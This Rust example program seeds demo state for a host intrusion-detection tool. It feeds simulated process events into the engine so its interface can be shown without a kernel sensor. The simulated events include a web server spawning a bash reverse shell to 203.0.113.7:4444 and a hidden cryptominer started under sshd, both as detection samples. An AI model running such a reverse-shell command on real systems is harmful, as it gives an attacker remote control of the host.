// SPDX-License-Identifier: Apache-2.0
//! Seeds a configuration and state directory with a few example cases, for
//! looking at the TUI or the desktop app without a sensor:
//!
//!     cargo run -p vigil-core --example demo_state -- /tmp/vigil-demo
//!     vigil-core --etc /tmp/vigil-demo/etc &
//!     vigil-gui --socket /tmp/vigil-demo/view.sock
//!
//! Nothing is loaded into the kernel and nothing needs root.
use vigil_core::config::Config;
use vigil_core::engine::Engine;
use vigil_proto::*;

fn k(pid: u32) -> ProcessKey {
    ProcessKey { pid, start_time_ns: u64::from(pid) * 100 }
}

fn ev(p: ProcessKey, cg: u64, kind: EventKind) -> Event {
    Event {
        schema: SCHEMA_VERSION.into(),
        seq: 0,
        boot_ns: 5_000_000_000,
        process: ProcessRef { pid: p.pid, tid: p.pid, start_time_ns: p.start_time_ns, uid: 33, gid: 33, cgroup_id: cg, comm: "x".into() },
        kind,
    }
}

fn image(path: &str, ino: u64) -> Image {
    Image { path: path.into(), path_truncated: false, file: FileKey { dev: 1, ino, generation: 0, ctime_sec: 0, ctime_nsec: 0, subvol: 0 }, flags: FileFlags::default() }
}

fn snap(e: &mut Engine, pid: u32, parent: u32, path: &str, cg: u64, t: u64) {
    e.on_event(ev(k(pid), cg, EventKind::Snapshot(SnapshotEvent { parent: k(parent), image: image(path, u64::from(pid)), argv: vec![path.into()], argv_truncated: false })), t);
}

fn exec(e: &mut Engine, pid: u32, parent: u32, path: &str, argv: &[&str], cg: u64, t: u64) {
    e.on_event(ev(k(parent), cg, EventKind::Fork(ForkEvent { child: k(pid), shares: false })), t);
    e.on_event(
        ev(k(pid), cg, EventKind::Exec(ExecEvent {
            filename: path.into(),
            image: image(path, u64::from(pid)),
            interpreter: None,
            argv: argv.iter().map(|s| s.to_string()).collect(),
            argv_truncated: false,
            parent: k(parent),
            verdict: Verdict::Allowed,
            stdin: Default::default(), stdout: Default::default(),
        })),
        t + 1,
    );
}

fn main() -> anyhow::Result<()> {
    let root = std::path::PathBuf::from(std::env::args().nth(1).unwrap_or_else(|| "/tmp/vigil-demo".into()));
    std::fs::create_dir_all(root.join("etc/rules.d"))?;
    let svc = root.join("cg/system.slice/nginx.service");
    std::fs::create_dir_all(&svc)?;
    let cg = std::os::unix::fs::MetadataExt::ino(&std::fs::metadata(&svc)?);
    let r = root.display();
    std::fs::write(
        root.join("etc/vigil.toml"),
        format!(
            "mode = \"shadow\"\nprofile = \"desktop\"\nhost = \"demo\"\nstate_dir = \"{r}/state\"\ncgroup_root = \"{r}/cg\"\n\
             api_socket = \"{r}/core.sock\"\nview_socket = \"{r}/view.sock\"\nsensor_socket = \"{r}/no-sensor.sock\"\n\
             responder_socket = \"{r}/no-responder.sock\"\ndecision_log_reserve_mb = 0\n"
        ),
    )?;
    std::fs::write(root.join("etc/rules.d/90-gui.toml"), "notify_only = [\"app_server_spawns_shell\"]\n")?;
    let mut e = Engine::new(Config::load(&root.join("etc"))?)?;
    snap(&mut e, 1, 0, "/usr/lib/systemd/systemd", 1, 1);
    snap(&mut e, 10, 1, "/usr/sbin/nginx", cg, 2);
    exec(&mut e, 11, 10, "/usr/bin/bash", &["bash", "-c", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"], cg, 3);
    snap(&mut e, 20, 1, "/usr/bin/sshd", 1, 10);
    exec(&mut e, 21, 20, "/tmp/.x/miner", &["/tmp/.x/miner", "--threads", "4"], 1, 11);
    e.flush()?;
    println!("demo state in {r}: run `vigil-core --etc {r}/etc`, then `vigil-gui --socket {r}/view.sock`");
    Ok(())
}
